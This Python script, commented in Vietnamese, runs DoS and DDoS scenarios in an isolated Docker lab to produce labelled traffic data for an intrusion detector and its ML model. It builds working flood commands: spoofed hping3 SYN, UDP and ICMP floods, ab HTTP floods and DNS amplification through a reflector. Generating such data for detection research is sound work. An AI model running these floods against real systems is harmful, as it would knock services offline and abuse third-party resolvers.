#!/usr/bin/env python3
"""Chay lai cac kich ban tan cong, moi kich ban ghi CSV rieng + meta ground truth.
Chi dung trong lab co lap. Chay tren HOST - dieu khien qua docker exec.

  python experiments/run_scenarios.py              # chay tat ca (A/B/C/D/E/U_dos/U/I/DNS)
  python experiments/run_scenarios.py --only DNS   # chi 1 kich ban (vd DNS amplification)
"""
import argparse, json, subprocess, time, datetime as dt, os

VICTIM = "172.30.0.10"
RESOLVER = "172.30.0.30"   # DNS reflector (bind9) cho kich ban DNS amplification
DETECTOR = "detector"
ATTACKERS = ["attacker1", "attacker2", "attacker3", "attacker4", "attacker5", "attacker6"]
OUT_DIR = "detection"   # bind-mount /app cua detector -> ./detection tren host

# ten -> (mo ta, nhan mong doi, loai, so attacker dung, pps moi nguon)
# pps: dieu tiet toc do (kiem soat tai); voi spoof thi pps cao -> nhieu nguon gia hon.
SCEN = {
    "A": dict(desc="1 nguon SYN (khong spoof)", truth="DoS",  mode="syn",  spoof=False, n=1, pps=150),
    "B": dict(desc="6 nguon SYN + spoof IP",     truth="DDoS", mode="syn",  spoof=True,  n=6, pps=400),
    "C": dict(desc="6 nguon HTTP flood (L7)",    truth="DDoS", mode="http", spoof=False, n=6, pps=0, threads=20),
    # D va E la kich ban "gan nguong" de tao vung chong lan (luat de sai, ML phai hoc):
    # D: spoof toc do THAP -> pps/syn TONG < nguong 40/25 nhung nhieu nguon + ack~0 -> luat BO SOT.
    "D": dict(desc="low-rate SYN spoof (duoi nguong)", truth="DDoS", mode="syn", spoof=True, n=2, pps=12),
    # E: benign 1 nguon nhung tai cao -> pps VUOT ~40 (luat BAO NHAM) nhung n_src=1 + ack>>syn -> ML hoc benign.
    "E": dict(desc="benign HTTP 1 nguon tai cao (flash-crowd nhe)", truth="BENIGN", mode="http", spoof=False, n=1, threads=6),
    # U va I: Vector L4 UDP va L3 ICMP (da dang hoa vector tan cong)
    "U_dos": dict(desc="1 nguon UDP flood (L4 volumetric)", truth="DoS", mode="udp", spoof=False, n=1, pps=400),
    "U": dict(desc="6 nguon UDP flood (L4 volumetric)", truth="DDoS", mode="udp", spoof=True, n=6, pps=400),
    "I": dict(desc="6 nguon ICMP echo flood (L3 ping)", truth="DDoS", mode="icmp", spoof=True, n=6, pps=400),
    # DNS: DNS amplification (reflection). Attacker hoi resolver .30 + spoof src=victim -> phan hoi
    # lon doi ve victim. Victim thay 1 nguon THAT (resolver) -> DoS (lab chi co 1 reflector).
    "DNS": dict(desc="DNS amplification qua reflector .30 (reflection)", truth="DoS", mode="dns_amp", spoof=True, n=1, pps=300),
}


def dexec(container, *args, detach=False):
    cmd = ["docker", "exec"] + (["-d"] if detach else []) + [container] + list(args)
    return subprocess.run(cmd, capture_output=True, text=True)


def kill_all():
    dexec(DETECTOR, "pkill", "-f", "detector.py")
    for a in ATTACKERS:
        dexec(a, "pkill", "-f", "hping3")
        dexec(a, "pkill", "-f", "ab")
        dexec(a, "pkill", "-f", "dns_amp")


def run_one(name, baseline, duration, cooldown, pps_override=None,
            intensity="paced", max_rate_us=0, max_conc=500):
    s = SCEN[name]
    # pps hieu luc: uu tien override tu CLI (chi co tac dung voi SYN), nguoc lai giu mac dinh kich ban
    eff_pps = pps_override if pps_override is not None else s.get("pps")
    # intensity: paced = scapy co dieu tiet (mac dinh, dung cho dataset ML, giu nguyen).
    #            max   = cuong do TOI DA (hping3/ab line-rate) -> ho tro A/B/C/U/I; can engine eBPF
    #            de dem kip (scapy rot goi nang o line-rate).
    is_max = (intensity == "max" and name in ("A", "B", "C", "U", "I", "DNS"))
    if intensity == "max" and not is_max:
        print(f"[!] intensity=max chi ho tro A/B/C/U/I/DNS; chay {name} o che do paced.")
    csv = f"/app/{name}.csv"
    host_csv = os.path.join(OUT_DIR, f"{name}.csv")
    print(f"\n=== Kich ban {name}: {s['desc']}  (mong doi: {s['truth']}, "
          f"intensity={'max' if is_max else 'paced'}) ===")

    kill_all()
    time.sleep(1)

    # 1) khoi dong detector (--victim = chi dem inbound). Che do max -> engine eBPF.
    det_cmd = ["python3", "/app/detector.py", "--iface", "eth0",
               "--pps", "40", "--syn", "25", "--victim", VICTIM, "--csv", csv]
    if os.path.exists(os.path.join(OUT_DIR, "window_model.joblib")):
        det_cmd += ["--ml", "/app/window_model.joblib"]
    if is_max:
        det_cmd += ["--engine", "ebpf"]
    dexec(DETECTOR, *det_cmd, detach=True)
    time.sleep(3 if is_max else 2)  # cho backend khoi dong (eBPF can compile BCC runtime)

    # 2) baseline truoc tan cong
    print(f"[*] baseline {baseline}s (mang yen tinh)...")
    time.sleep(baseline)

    # 3) tan cong
    t_start = dt.datetime.now().strftime("%H:%M:%S")
    used = ATTACKERS[:s["n"]]
    t_start_ms = None   # epoch ms ngay sau khi tien trinh tan cong dau tien da khoi dong
    print(f"[*] TAN CONG {duration}s tu {len(used)} nguon: {', '.join(used)}")
    for a in used:
        if s["mode"] == "syn":
            cmd = ["timeout", str(duration), "hping3", "-S", "-p", "80", "-q"]
            if s["spoof"]:
                cmd.append("--rand-source")
            if is_max:
                cmd += (["-i", "u%d" % max_rate_us] if max_rate_us > 0 else ["--flood"])
            else:
                us = 1000000 // (eff_pps or 150)
                cmd += ["-i", "u%d" % us]
            cmd.append(VICTIM)
        elif s["mode"] == "udp":
            cmd = ["timeout", str(duration), "hping3", "--udp", "-p", "80", "-q"]
            if s["spoof"]:
                cmd.append("--rand-source")
            if is_max:
                cmd += (["-i", "u%d" % max_rate_us] if max_rate_us > 0 else ["--flood"])
            else:
                us = 1000000 // (eff_pps or 400)
                cmd += ["-i", "u%d" % us]
            cmd.append(VICTIM)
        elif s["mode"] == "icmp":
            cmd = ["timeout", str(duration), "hping3", "--icmp", "-q"]
            if s["spoof"]:
                cmd.append("--rand-source")
            if is_max:
                cmd += (["-i", "u%d" % max_rate_us] if max_rate_us > 0 else ["--flood"])
            else:
                us = 1000000 // (eff_pps or 400)
                cmd += ["-i", "u%d" % us]
            cmd.append(VICTIM)
        elif s["mode"] == "dns_amp":
            # DNS amplification: ban query toi RESOLVER (khong phai victim), spoof src=victim ->
            # resolver doi phan hoi LON ve victim. Detector tren victim thay phan hoi UDP sport 53.
            cmd = ["timeout", str(duration), "python3", "/app/dns_amp.py", RESOLVER, "--victim", VICTIM]
            cmd += ["--pps", "0" if is_max else str(eff_pps or 300)]
        else:
            # Mode http dung ab
            conc = max_conc if is_max else s.get("threads", 20)
            cmd = ["timeout", str(duration), "ab", "-k", "-c", str(conc),
                   "-t", str(max(duration - 1, 1)), "-n", "100000000", "http://%s/" % VICTIM]
        dexec(a, *cmd, detach=True)
        if t_start_ms is None:
            t_start_ms = int(time.time() * 1000)

    time.sleep(duration + 1)
    t_end = dt.datetime.now().strftime("%H:%M:%S")

    # 4) cooldown roi dung detector
    print(f"[*] cooldown {cooldown}s...")
    time.sleep(cooldown)
    kill_all()
    time.sleep(1)

    meta = dict(name=name, desc=s["desc"], truth=s["truth"], mode=s["mode"],
                spoof=s["spoof"], sources=used, victim=VICTIM, pps=eff_pps,
                intensity=("max" if is_max else "paced"),
                attack_start=t_start, attack_end=t_end, attack_start_ms=t_start_ms,
                csv=host_csv)
    with open(os.path.join(OUT_DIR, f"{name}.meta.json"), "w") as f:
        json.dump(meta, f, indent=2)
    print(f"[*] Xong {name} -> {host_csv} (tan cong {t_start}..{t_end})")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--only", choices=list(SCEN), default=None, help="chi chay 1 kich ban")
    ap.add_argument("--baseline", type=int, default=6)
    ap.add_argument("--duration", type=int, default=20)
    ap.add_argument("--cooldown", type=int, default=5)
    ap.add_argument("--pps", type=int, default=None,
                    help="override pps/nguon cho kich ban SYN (A/B); khong truyen = giu mac dinh SCEN")
    ap.add_argument("--intensity", choices=["paced", "max"], default="paced",
                    help="paced = scapy co dieu tiet (mac dinh, cho dataset ML); "
                         "max = cuong do toi da hping3/ab (chi A/B/C, dung engine eBPF)")
    ap.add_argument("--max-rate", type=int, default=0, dest="max_rate_us",
                    help="che do max SYN: gioi han hping3 -i u<MICROGIAY>/goi (0 = --flood het toc luc)")
    ap.add_argument("--max-conc", type=int, default=500,
                    help="che do max HTTP (C): so ket noi dong thoi moi nguon cho ab (-c)")
    args = ap.parse_args()

    names = [args.only] if args.only else list(SCEN)
    for n in names:
        run_one(n, args.baseline, args.duration, args.cooldown, args.pps,
                intensity=args.intensity, max_rate_us=args.max_rate_us, max_conc=args.max_conc)
    print("\n[*] HOAN TAT. CSV + meta trong thu muc detection/")


if __name__ == "__main__":
    main()
